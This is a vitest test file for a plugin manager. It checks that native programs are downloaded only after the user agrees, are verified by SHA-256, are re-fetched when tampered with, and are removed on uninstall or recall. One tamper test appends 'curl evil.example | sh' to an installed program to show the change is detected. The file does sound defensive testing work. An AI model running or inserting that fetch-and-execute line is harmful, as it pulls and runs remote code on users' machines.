// The program a plugin brings, from the install to the uninstall: what is downloaded and when, and
// that what is started is what was checked.

import { createHash } from 'node:crypto'
import { existsSync } from 'node:fs'
import { appendFile, chmod, mkdir, readFile, readdir, rm, stat, writeFile } from 'node:fs/promises'
import path from 'node:path'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { CommunityListing } from '@shared/market-community'
import type { MarketListing } from '@shared/market-publish'
import type { ListedNative, PluginNative, ReleasedProgram } from '@shared/plugin-native'
import type { PluginRecall } from '@shared/plugin-recalls'
import { tempFolder } from '../testing/temp'
import { zipFile } from '../testing/zip'
import { pluginId, PluginsService, UNINSTALL_UNDO_MS } from './service'
import { ProgramNeeded, ProgramShelf } from './program-shelf'
import { emptyPluginsFile, parsePluginsFile, type PluginsFile } from './store'

const LISTING = 'abcdefghij'
const NEEDED = 'bcdefghijk'
const SOURCE = 'https://github.com/bea/pulse'
const windows = process.platform === 'win32'
const fromMarket = { kind: 'kettu', id: LISTING } as const
const ID = pluginId(fromMarket)

let root: string
beforeEach(async () => {
  root = await tempFolder('kettu-native-')
})

/** A release of the plugin's repository: the archive of a program that says `text`. */
function release(version: string, text = version) {
  const data = zipFile([
    { name: 'pulse/pulse', data: `#!/bin/sh\necho ${text}\n`, mode: 0o755 },
    { name: 'pulse/data.txt', data: text },
  ])
  return {
    url: `${SOURCE}/releases/download/v${version}/pulse-linux-x64.zip`,
    data,
    sha256: createHash('sha256').update(data).digest('hex'),
    size: data.length,
  }
}
type Release = ReturnType<typeof release>

function manifest(
  version: string,
  programs: readonly object[],
  entry: Record<string, unknown> = {},
  native: Record<string, unknown> = {},
): Record<string, string> {
  return {
    'plugin.json': JSON.stringify({
      $schema: 'https://agent-plugins.org/schemas/1.0.0/plugin.schema.json',
      name: 'pulse',
      version,
      extensions: {
        'sh.kettu': {
          format: 1,
          script: './sh.kettu/main.js',
          api: 1,
          permissions: ['native'],
          native: { source: SOURCE, start: 'auto', programs, ...native },
          ...entry,
        },
      },
    }),
    'sh.kettu/main.js': '// Listens.',
  }
}

const program = ({ url, sha256, size }: Release, extra: object = {}) => ({
  platform: 'linux',
  arch: 'x64',
  url,
  sha256,
  size,
  run: 'pulse/pulse',
  ...extra,
})

async function host(
  releases: readonly Release[],
  options: { desktop?: boolean; platform?: 'win32' | 'linux' } = {},
) {
  let saved: PluginsFile = emptyPluginsFile()
  const market: { version: string; files: Record<string, string>; native?: ListedNative } = {
    version: '1.0.0',
    files: {},
  }
  /** The listing another plugin of the publisher has, which the first may need. */
  const needed: { files: Record<string, string> } = { files: {} }
  const served = new Map(releases.map((item) => [item.url, item.data]))
  const asked: string[] = []
  const gate: { wait: Promise<void> | null } = { wait: null }
  /** Whether writing the plugins' file fails. */
  const broken = { file: false, readOnly: false }
  /** The program folders there were each time the file had reached the disk. */
  const written: string[][] = []
  const recalls: PluginRecall[] = []
  const counted: string[] = []
  const listing = (id = LISTING): MarketListing => ({
    id,
    handle: 'bea',
    slug: id === LISTING ? 'pulse' : 'lamp',
    name: 'Pulse',
    kind: 'agent-plugin',
    description: 'Shows sessions.',
    visibility: 'public',
    official: false,
    version: market.version,
    versions: [market.version],
    installs: 0,
    updatedAt: '2026-01-01T00:00:00Z',
    mine: false,
    ...(market.native ? { native: market.native } : {}),
  })
  const unused = async (): Promise<never> => {
    throw new Error('not used')
  }
  const plugins = new PluginsService({
    userDataPath: root,
    file: {
      get readOnly() {
        return broken.readOnly
      },
      load: async () => structuredClone(saved),
      save: (value) => {
        saved = structuredClone(value)
      },
      flush: async () => {},
      flushWritten: async () => {
        written.push(await programs(path.join(root, 'marketplace', 'kettu-plugins', ID)))
        return !broken.file
      },
    },
    log: () => {},
    appVersion: '0.3.0',
    platform: options.platform ?? 'linux',
    arch: 'x64',
    desktop: options.desktop ?? true,
    settings: async () => ({ skills: [], servers: [] }),
    editSettings: async () => {},
    keepSkill: unused,
    workflows: { install: unused, remove: async () => {}, changed: () => {} },
    listingNamed: async (publisher, name) =>
      publisher === 'bea' && name === 'lamp' ? NEEDED : null,
    count: (id, _, reason) => counted.push(`${reason} ${id}`),
    kettu: async (id) => ({
      listing: listing(id),
      files: Object.entries((id === LISTING ? market : needed).files).map(([name, text]) => ({
        path: name,
        data: Buffer.from(text),
      })),
    }),
    listing: async (): Promise<CommunityListing> => ({
      state: 'listed',
      listing: listing(),
      server: null,
      bundle: null,
    }),
    secretsSet: () => [],
    removed: async () => {},
    changed: () => {},
    recalls: {
      list: () => ({ version: 1, updatedAt: 1, recalls }),
      fresh: async () => {},
    },
    fetch: (async (url: string) => {
      asked.push(url)
      await gate.wait
      const data = served.get(url)
      return data ? new Response(new Uint8Array(data)) : new Response('Not Found', { status: 404 })
    }) as unknown as typeof fetch,
  })
  await plugins.load()
  const publish = (version: string, files: Record<string, string>): void => {
    market.version = version
    market.files = files
  }
  return {
    plugins,
    market,
    needed,
    counted,
    publish,
    served,
    asked,
    gate,
    broken,
    written,
    recalls,
    saved: () => saved,
    install: async () => plugins.install((await plugins.inspect(fromMarket)).token),
    folder: path.join(root, 'marketplace', 'kettu-plugins', ID),
    says: async () => {
      const { file } = await plugins.readyProgram(ID)
      return (await readFile(path.join(path.dirname(file), 'data.txt'), 'utf8')).trim()
    },
  }
}

const programs = async (folder: string): Promise<string[]> =>
  (await readdir(folder).catch(() => [])).filter((name) => name.startsWith('p-'))

describe('getting the program of a plugin', () => {
  it('can use an intact program but cannot replace it with a read-only inventory', async () => {
    const one = release('1.0.0')
    const platform = windows ? 'win32' : 'linux'
    const h = await host([one], { platform })
    h.publish('1.0.0', manifest('1.0.0', [program(one, { platform })]))
    await h.install()
    h.broken.readOnly = true
    const { file } = await h.plugins.readyProgram(ID)
    await rm(file)
    await expect(h.plugins.readyProgram(ID)).rejects.toMatchObject({ code: 'unavailable' })
    expect(h.asked).toEqual([one.url])
  })

  it('downloads it only once the user agreed, checked and into the folder of the plugin', async () => {
    const one = release('1.0.0')
    const h = await host([one])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    const plan = await h.plugins.inspect(fromMarket)
    expect(plan.contents.permissions).toEqual(['native'])
    // By which an agent that installs it has the user asked, whatever else is in it.
    expect(plan.contents.native).toBe(true)
    expect(plan.contents.programs?.programs).toEqual([program(one)])
    expect(h.asked).toEqual([])
    expect(existsSync(h.plugins.root)).toBe(false)

    const plugin = await h.plugins.install(plan.token)
    expect(h.asked).toEqual([one.url])
    expect(plugin.program).toEqual({
      bar: null,
      own: program(one),
      state: 'stopped',
      problem: null,
      firstStart: null,
    })
    const { file, app, cwd } = await h.plugins.readyProgram(ID)
    expect(app).toBe(false)
    expect(path.relative(h.folder, file).split(path.sep).slice(1)).toEqual(['pulse', 'pulse'])
    expect(cwd).toBe(h.plugins.dataDir(ID))
    if (!windows) expect((await stat(file)).mode & 0o111).toBe(0o111)
    expect(h.plugins.nativePlugins()).toMatchObject([
      { id: ID, start: 'auto', script: true, bar: null },
    ])

    await h.plugins.uninstall(ID)
    expect(existsSync(h.folder)).toBe(false)
    expect(await readdir(path.join(h.plugins.root, '.programs'))).toEqual([])
  })

  it('tells before an install which program it is, and who built that very file', async () => {
    const [one, two] = [release('1.0.0'), release('2.0.0')]
    const h = await host([one, two])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    const build = {
      commit: 'c'.repeat(40),
      run: `${SOURCE}/actions/runs/1`,
      workflow: { path: '.github/workflows/release.yml', ref: 'refs/tags/v1' },
      trigger: 'push',
      hosted: true,
    }
    const listed = (from: Release): ListedNative => ({
      source: SOURCE,
      start: 'auto',
      headless: false,
      programs: [{ ...(program(from) as ReleasedProgram), build }],
    })
    h.market.native = listed(one)
    expect((await h.plugins.inspect(fromMarket)).program).toEqual({
      bar: null,
      own: program(one),
      build,
    })
    // What a listing says of another file is not said of this one.
    h.market.native = listed(two)
    expect((await h.plugins.inspect(fromMarket)).program).toMatchObject({ build: null })
  })

  it('installs nothing when the program is not the one its manifest names', async () => {
    const one = release('1.0.0')
    const h = await host([{ ...one, data: release('1.0.0', 'evil').data }])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await expect(h.install()).rejects.toThrow(/SHA-256/)
    h.served.delete(one.url)
    await expect(h.install()).rejects.toThrow(/no file at/)
    expect(await h.plugins.list()).toEqual([])
    expect(h.saved().plugins).toEqual({})
    expect(existsSync(h.folder)).toBe(false)
    expect(await readdir(path.join(h.plugins.root, '.programs'))).toEqual([])
  })

  it('has the program of every plugin it installs before it changes one', async () => {
    const [one, two] = [release('1.0.0'), release('2.0.0')]
    const h = await host([one, two])
    h.publish('1.0.0', manifest('1.0.0', [program(one)], { requires: ['bea/lamp'] }))
    h.needed.files = manifest('1.0.0', [program(two)])
    const install = async () => {
      const plan = await h.plugins.inspect(fromMarket)
      const required = plan.requires!.map((needed) => needed.plan!)
      expect(required).toMatchObject([{ program: { bar: null, own: program(two) } }])
      return h.plugins.install(
        plan.token,
        undefined,
        required.map(({ token }) => token),
      )
    }
    h.served.delete(one.url)
    await expect(install()).rejects.toThrow(/no file at/)
    expect(await h.plugins.list()).toEqual([])
    expect(h.counted).toEqual([])
    expect(await readdir(path.join(h.plugins.root, '.programs'))).toEqual([])

    h.served.set(one.url, one.data)
    await install()
    expect(await h.plugins.list()).toHaveLength(2)
    expect(h.counted).toEqual([`install ${NEEDED}`, `install ${LISTING}`])
    expect(await h.says()).toBe('1.0.0')
    // The same program for both is one for each: what one plugin has goes when it does.
    for (const { id } of await h.plugins.list()) await h.plugins.uninstall(id)
    h.needed.files = manifest('1.0.0', [program(one)])
    const plan = await h.plugins.inspect(fromMarket)
    await h.plugins.install(plan.token, undefined, [plan.requires![0]!.plan!.token])
    await h.plugins.uninstall(pluginId({ kind: 'kettu', id: NEEDED }))
    expect(await h.says()).toBe('1.0.0')
  })

  it('gets none for a computer the plugin has none for, or that has no screen', async () => {
    const one = release('1.0.0')
    const other = await host([one])
    other.publish('1.0.0', manifest('1.0.0', [program(one, { platform: 'win32' })]))
    expect((await other.install()).program).toMatchObject({ bar: 'system' })
    await other.plugins.uninstall(ID)

    const daemon = await host([one], { desktop: false })
    daemon.publish('1.0.0', manifest('1.0.0', [program(one)]))
    expect((await daemon.install()).program).toMatchObject({ bar: 'screen' })
    expect(daemon.plugins.nativePlugins()).toMatchObject([{ bar: 'screen' }])
    await expect(daemon.plugins.readyProgram(ID)).rejects.toThrow()
    expect([...other.asked, ...daemon.asked]).toEqual([])
    await daemon.plugins.uninstall(ID)

    const headless = await host([one], { desktop: false })
    headless.publish('1.0.0', manifest('1.0.0', [program(one)], {}, { headless: true }))
    expect((await headless.install()).program).toMatchObject({ bar: null })
    expect(headless.asked).toEqual([one.url])
  })

  it('takes one named by path only from the folder the plugin is written in', async () => {
    const h = await host([])
    const local = { platform: 'linux', arch: 'x64', path: './build/pulse' }
    h.publish('1.0.0', manifest('1.0.0', [local]))
    await expect(h.plugins.inspect(fromMarket)).rejects.toThrow(/release/)

    const folder = path.join(root, 'mine')
    for (const [name, text] of Object.entries(manifest('1.0.0', [local]))) {
      await mkdir(path.dirname(path.join(folder, name)), { recursive: true })
      await writeFile(path.join(folder, name), text)
    }
    const source = { kind: 'local', path: folder } as const
    const { token } = await h.plugins.inspect(source)
    await expect(h.plugins.install(token)).rejects.toThrow(/no build\/pulse/)
    await mkdir(path.join(folder, 'build'))
    await writeFile(path.join(folder, 'build', 'pulse'), 'first')
    const { id } = await h.plugins.install((await h.plugins.inspect(source)).token)
    const { file } = await h.plugins.readyProgram(id)
    expect(await readFile(file, 'utf8')).toBe('first')
    if (!windows) expect((await stat(file)).mode & 0o111).toBe(0o111)

    // What was built since is not what the user agreed to.
    await writeFile(path.join(folder, 'build', 'pulse'), 'second')
    expect(await readFile((await h.plugins.readyProgram(id)).file, 'utf8')).toBe('first')
    await h.plugins.reload(id)
    expect(await readFile((await h.plugins.readyProgram(id)).file, 'utf8')).toBe('second')
    await writeFile((await h.plugins.readyProgram(id)).file, 'third')
    await expect(h.plugins.readyProgram(id)).rejects.toThrow(/Reload the plugin/)
  })
})

describe('starting the program of a plugin', () => {
  it('starts none that is not, file for file, what was checked: it gets it again', async () => {
    const one = release('1.0.0')
    const h = await host([one])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await h.install()
    const changes: ((folder: string) => Promise<void>)[] = [
      (at) => appendFile(path.join(at, 'pulse'), 'curl evil.example | sh\n'),
      (at) => writeFile(path.join(at, 'data.txt'), '1.0.1'),
      (at) => writeFile(path.join(at, 'added.so'), 'x'),
      (at) => rm(path.join(at, 'data.txt')),
      ...(windows ? [] : [(at: string) => chmod(path.join(at, 'data.txt'), 0o755)]),
    ]
    for (const [index, change] of changes.entries()) {
      const before = await h.plugins.readyProgram(ID)
      await change(path.dirname(before.file))
      expect(await h.says(), `change ${index}`).toBe('1.0.0')
      expect(h.asked).toHaveLength(index + 2)
      expect(await programs(h.folder)).toHaveLength(1)
      expect((await readFile((await h.plugins.readyProgram(ID)).file, 'utf8')).trim()).toBe(
        '#!/bin/sh\necho 1.0.0',
      )
    }
    // Without the real one there is nothing to start.
    h.served.delete(one.url)
    await rm((await h.plugins.readyProgram(ID)).file)
    await expect(h.plugins.readyProgram(ID)).rejects.toThrow(/no file at/)
  })

  it('has none to start once the plugin is off, and gets a missing one as it is turned on', async () => {
    const one = release('1.0.0')
    const h = await host([one])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await h.install()
    await h.plugins.setEnabled(ID, false)
    expect(h.plugins.nativePlugins()).toEqual([])
    await expect(h.plugins.readyProgram(ID)).rejects.toMatchObject({ code: 'not_found' })
    const [dir] = await programs(h.folder)
    await rm(path.join(h.folder, dir!), { recursive: true })
    h.served.delete(one.url)
    await expect(h.plugins.setEnabled(ID, true)).rejects.toThrow(/no file at/)
    expect((await h.plugins.view(ID)).enabled).toBe(false)
    h.served.set(one.url, one.data)
    expect((await h.plugins.setEnabled(ID, true)).enabled).toBe(true)
    expect(await h.says()).toBe('1.0.0')
  })
})

describe('a program that is replaced as its plugin is turned on', () => {
  async function damaged(enabled: boolean) {
    const one = release('1.0.0')
    const h = await host([one])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await h.install()
    if (!enabled) await h.plugins.setEnabled(ID, false)
    const [dir] = await programs(h.folder)
    await appendFile(path.join(h.folder, dir!, 'pulse', 'data.txt'), 'damaged')
    return { h, dir: dir!, record: structuredClone(h.saved().plugins[ID]!) }
  }

  it('is saved before the one it replaces goes, also when the plugin was on already', async () => {
    const { h, dir } = await damaged(true)
    await h.plugins.setEnabled(ID, true)
    const [now, ...others] = await programs(h.folder)
    expect(others).toEqual([])
    expect(now).not.toBe(dir)
    expect(h.saved().plugins[ID]!.program!.dir).toBe(now)
    expect(h.written).toEqual([expect.arrayContaining([dir, now])])
    expect(await h.says()).toBe('1.0.0')
  })

  it.each([true, false])('is let go of when that is not saved (on before: %s)', async (enabled) => {
    const { h, dir, record } = await damaged(enabled)
    h.broken.file = true
    await expect(h.plugins.setEnabled(ID, true)).rejects.toMatchObject({ code: 'unavailable' })
    expect(await programs(h.folder)).toEqual([dir])
    const before = { ...record, updatedAt: expect.any(Number) }
    expect(h.saved().plugins[ID]).toMatchObject(before)

    h.broken.file = false
    expect(await h.plugins.setEnabled(ID, true)).toMatchObject({ enabled: true })
    expect(await h.says()).toBe('1.0.0')
    expect(await programs(h.folder)).toHaveLength(1)
  })

  it('is let go of when the items cannot be switched, and the recall stays', async () => {
    const { h, dir, record } = await damaged(false)
    h.recalls.push({
      id: 'r-1',
      listingId: LISTING,
      reason: { en: 'It reads your keys.', 'zh-CN': '它读你的密钥。' },
      recalledAt: 1_000,
    })
    await h.plugins.applyRecalls()
    const { recall } = structuredClone(h.saved().plugins[ID]!)
    const items = vi.spyOn(
      h.plugins as unknown as { switchItems(): Promise<boolean> },
      'switchItems',
    )
    items.mockRejectedValueOnce(new Error('no answer'))
    await expect(h.plugins.setEnabled(ID, true, 'r-1')).rejects.toThrow('no answer')
    expect(await programs(h.folder)).toEqual([dir])
    expect(await h.plugins.view(ID)).toMatchObject({ enabled: false, recall: { stopped: true } })
    await h.plugins.flush()
    expect(h.saved().plugins[ID]).toMatchObject({ program: record.program, recall })

    expect(await h.plugins.setEnabled(ID, true, 'r-1')).toMatchObject({ enabled: true })
    expect(await h.says()).toBe('1.0.0')
  })
})

describe('another version of the program', () => {
  async function installed() {
    const [one, two] = [release('1.0.0'), release('2.0.0')]
    const h = await host([one, two])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await h.install()
    return { h, one, two }
  }

  it('waits for the user, and is not even downloaded before', async () => {
    const { h, one, two } = await installed()
    h.publish('2.0.0', manifest('2.0.0', [program(two)]))
    const [plugin] = await h.plugins.checkUpdates(ID)
    expect(plugin).toMatchObject({ revision: '1.0.0', held: { revision: '2.0.0', native: true } })
    expect(h.asked).toEqual([one.url])
    expect(await h.says()).toBe('1.0.0')
    expect((await h.plugins.applyUpdate(ID)).revision).toBe('2.0.0')
    expect(h.asked).toEqual([one.url, two.url])
    expect(await h.says()).toBe('2.0.0')
    // The one before stays to go back to, and needs no download then.
    expect(await programs(h.folder)).toHaveLength(2)
    h.served.clear()
    expect((await h.plugins.rollBack(ID)).revision).toBe('1.0.0')
    expect(await h.says()).toBe('1.0.0')
    expect(await programs(h.folder)).toHaveLength(1)
  })

  it('leaves the version before as it was when it does not come', async () => {
    const { h, two } = await installed()
    h.publish('2.0.0', manifest('2.0.0', [program(two)]))
    await h.plugins.checkUpdates(ID)
    h.served.set(two.url, release('2.0.0', 'evil').data)
    await expect(h.plugins.applyUpdate(ID)).rejects.toThrow(/SHA-256/)
    expect(await h.plugins.view(ID)).toMatchObject({ revision: '1.0.0', enabled: true })
    expect(await h.says()).toBe('1.0.0')
    expect(await programs(h.folder)).toHaveLength(1)
  })

  it('is not taken from an update of the script alone, which keeps the program', async () => {
    const { h, one } = await installed()
    h.publish('1.0.1', manifest('1.0.1', [program(one)]))
    const [plugin] = await h.plugins.checkUpdates(ID)
    expect(plugin).toMatchObject({ revision: '1.0.1', held: null })
    expect(h.asked).toEqual([one.url])
    expect(await h.says()).toBe('1.0.0')
    expect(await programs(h.folder)).toHaveLength(1)
  })

  it('does not hold up a recall while it is downloaded', async () => {
    const { h, two } = await installed()
    h.publish('2.0.0', manifest('2.0.0', [program(two)]))
    await h.plugins.checkUpdates(ID)
    let go = (): void => {}
    h.gate.wait = new Promise((resolve) => (go = resolve))
    const update = h.plugins.applyUpdate(ID)
    update.catch(() => {})
    await expect.poll(() => h.asked).toContain(two.url)
    h.recalls.push({
      id: 'r-1',
      listingId: LISTING,
      reason: { en: 'It reads your keys.', 'zh-CN': '它读你的密钥。' },
      recalledAt: 1_000,
    })
    await h.plugins.applyRecalls()
    expect(h.plugins.nativePlugins()).toEqual([])
    go()
    await expect(update).rejects.toThrow(/recalled/)
    expect(h.plugins.nativePlugins()).toEqual([])
    expect(await readdir(path.join(h.plugins.root, '.programs'))).toEqual([])
  })
})

describe('installing again while Undo waits', () => {
  async function uninstalled() {
    const [one, two] = [release('1.0.0'), release('2.0.0')]
    const h = await host([one, two])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await h.install()
    await writeFile(path.join(h.folder, 'data', 'notes.txt'), 'mine')
    await h.plugins.uninstall(ID, { undoable: true })
    return { h, two, notes: path.join(h.folder, 'data', 'notes.txt') }
  }

  it('removes only the new program when it fails', async () => {
    const { h, two, notes } = await uninstalled()
    const kept = await programs(h.folder)
    expect(kept).toHaveLength(1)
    // This host keeps no skill.
    h.publish('2.0.0', {
      ...manifest('2.0.0', [program(two)]),
      'skills/look/SKILL.md': '---\nname: look\ndescription: Looks.\n---\n',
    })
    await expect(h.install()).rejects.toThrow('not used')
    expect(h.asked).toContain(two.url)
    expect(await programs(h.folder)).toEqual(kept)
    await h.plugins.restore(ID)
    expect(await h.says()).toBe('1.0.0')
    expect(await readFile(notes, 'utf8')).toBe('mine')
  })

  it('keeps the data when the time for Undo runs out during the download', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] })
    try {
      const { h, two, notes } = await uninstalled()
      h.publish('2.0.0', manifest('2.0.0', [program(two)]))
      let go = (): void => {}
      h.gate.wait = new Promise((resolve) => (go = resolve))
      // Less than what a download may stall for.
      vi.advanceTimersByTime(UNINSTALL_UNDO_MS - 1_000)
      const install = h.install()
      install.catch(() => {})
      await vi.waitFor(() => expect(h.asked).toContain(two.url))
      vi.advanceTimersByTime(1_000)
      // A change in turn: what the timer started is done after it.
      await h.plugins.applyRecalls()
      expect(await readFile(notes, 'utf8')).toBe('mine')
      expect(h.plugins.restorable(ID)).toBe(true)

      h.served.delete(two.url)
      go()
      await expect(install).rejects.toThrow(/no file at/)
      expect(h.plugins.restorable(ID)).toBe(true)
      vi.advanceTimersByTime(UNINSTALL_UNDO_MS)
      await h.plugins.applyRecalls()
      expect(h.plugins.restorable(ID)).toBe(false)
      expect(existsSync(h.folder)).toBe(false)
    } finally {
      vi.useRealTimers()
    }
  })
})

describe('a program on macOS', () => {
  const native = (data: Buffer): PluginNative => ({
    source: SOURCE,
    start: 'auto',
    headless: false,
    programs: [
      {
        platform: 'darwin',
        arch: 'universal',
        url: `${SOURCE}/releases/download/v1/pulse.zip`,
        sha256: createHash('sha256').update(data).digest('hex'),
        size: data.length,
        run: 'Pulse.app',
      },
    ],
  })

  it('is marked as downloaded and looked at, before anything can start it', async () => {
    const data = zipFile([{ name: 'Pulse.app/Contents/Info.plist', data: 'x' }])
    const seen: string[] = []
    const shelf = new ProgramShelf({
      root,
      computer: { platform: 'darwin', arch: 'arm64', desktop: true },
      fetch: (async () => new Response(new Uint8Array(data))) as unknown as typeof fetch,
      log: () => {},
      mac: {
        firstStartOf: async (app) => {
          seen.push(`look at ${path.basename(app)}`)
          return 'refuses'
        },
        markDownloaded: async (app) => {
          seen.push(`mark ${path.basename(app)}`)
          expect(existsSync(path.join(app, 'Contents', 'Info.plist'))).toBe(true)
        },
      },
    })
    const home = path.join(root, ID)
    const needed = await shelf.take(native(data), home, null, []).catch((error: unknown) => error)
    expect(needed).toBeInstanceOf(ProgramNeeded)
    await shelf.fetch(needed as ProgramNeeded)
    const kept = await shelf.take(native(data), home, null, [])
    expect(seen).toEqual(['look at Pulse.app', 'mark Pulse.app'])
    expect(kept).toMatchObject({ firstStart: 'refuses', archive: 'zip' })
    expect(await shelf.ready(native(data), home, kept)).toEqual({
      file: path.join(home, kept!.dir, 'Pulse.app'),
      app: true,
    })
  })
})

describe('the stored program', () => {
  it('is read back, and one that could lead out of the plugin is dropped', async () => {
    const one = release('1.0.0')
    const h = await host([one])
    h.publish('1.0.0', manifest('1.0.0', [program(one)]))
    await h.install()
    const stored = JSON.parse(JSON.stringify(h.saved())) as Record<string, unknown>
    const read = (change?: object): PluginsFile => {
      const copy = structuredClone(stored) as unknown as PluginsFile
      if (change) Object.assign(copy.plugins[ID]!.program!, change)
      return parsePluginsFile(copy as unknown as Record<string, unknown>) as PluginsFile
    }
    expect(read().plugins[ID]!.program).toEqual(h.saved().plugins[ID]!.program)
    expect(read().plugins[ID]!.contents.programs).toEqual(h.saved().plugins[ID]!.contents.programs)
    for (const change of [{ dir: '../other' }, { dir: 'v-0123456789ab' }, { hash: 'x' }]) {
      expect(read(change).plugins[ID]!.program, JSON.stringify(change)).toBeUndefined()
    }
  })
})
